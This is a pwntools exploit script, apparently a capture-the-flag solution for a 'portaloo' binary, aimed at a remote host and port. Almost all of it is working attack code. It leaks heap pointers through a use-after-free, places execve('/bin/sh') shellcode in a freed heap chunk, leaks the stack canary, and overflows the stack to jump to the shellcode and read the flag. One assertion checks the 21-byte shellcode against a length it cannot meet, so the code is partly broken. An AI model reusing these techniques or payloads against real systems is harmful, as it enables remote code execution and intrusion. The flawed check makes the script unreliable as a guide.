#!/usr/bin/env python3

from pwn import *

exe = ELF('portaloo_patched', checksec=False)
libc = ELF('libc.so.6', checksec=False)
context.binary = exe
context.terminal = [
    '/mnt/c/Windows/System32/cmd.exe', '/c', 'start', 'wt.exe', '-w', 
    '0', 'split-pane','-d', '.', 'wsl.exe','-d', 'Parrot', 'bash', '-c'
]

info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        brva 0x000000000000146E
        brva 0x0000000000001618
        brva 0x000000000000179C
        brva 0x00000000000018EC
        brva 0x000000000000170C
        brva 0x0000000000001956
        c
        ''')
        input()


if args.REMOTE:
    p = remote('154.57.164.64', 35543)
else:
    p = process([exe.path])

def create_portal(num):
    slna(b'> ', 1)
    slna(b'number: ', num)

def destroy_portal(num):
    slna(b'> ', 2)
    slna(b'number: ', num)

def upgrade_portal(num, data):
    slna(b'> ', 3)
    slna(b'number: ', num)
    sa(b'data: ', data)

create_portal(0)
create_portal(1)
destroy_portal(0)
destroy_portal(1)
GDB()
slna(b'> ', 4)
p.recvuntil(b'Coordinate: 0 ---- Data: ')
heap_leak = u64(p.recvline()[:-1].ljust(8, b'\x00'))
heap_base = heap_leak << 12
p.recvuntil(b'Coordinate: 1 ---- Data: ')
leak2 = u64(p.recvline()[:-1].ljust(8, b'\x00'))
debug(f'heap_leak: {hex(heap_leak)}')
debug(f'heap base: {hex(heap_base)}')

"""
unsigned __int64 upgrade_portal()
{
  unsigned int v1; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("Insert portal number: ");
  __isoc99_scanf("%d", &v1);
  if ( v1 <= 1 && slots[v1] )
  {
    printf("Enter data: ");
    read(0, (void *)slots[v1], 21uLL);
    puts("Portal upgraded.");
  }
  else
  {
    puts("Invalid portal number.");
  }
  return v2 - __readfsqword(0x28u);
}
"""
shellcode = "\xf7\xe6\x50\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x48\x89\xe7\xb0\x3b\x0f\x05"
debug(f'length of shellcode: {len(str(shellcode))}')
assert len(shellcode) > 21, "Shellcode failed!"
upgrade_portal(1, shellcode)

slna(b'> ', 5)
sa(b'> ', cyclic(72+1))
p.recvuntil(b'raaas')
canary = u64(b'\x00' + p.recv(7))
stack = u64(p.recv(6) + b'\x00\x00')
debug(f'canary: {hex(canary)}')
debug(f'stack: {hex(stack)}')

sa(b'words: ', b'\x00' * 72 + p64(canary) + p64(0) + p64(heap_base + 0x2d0) )
sl(b'cat flag*')

p.interactive()
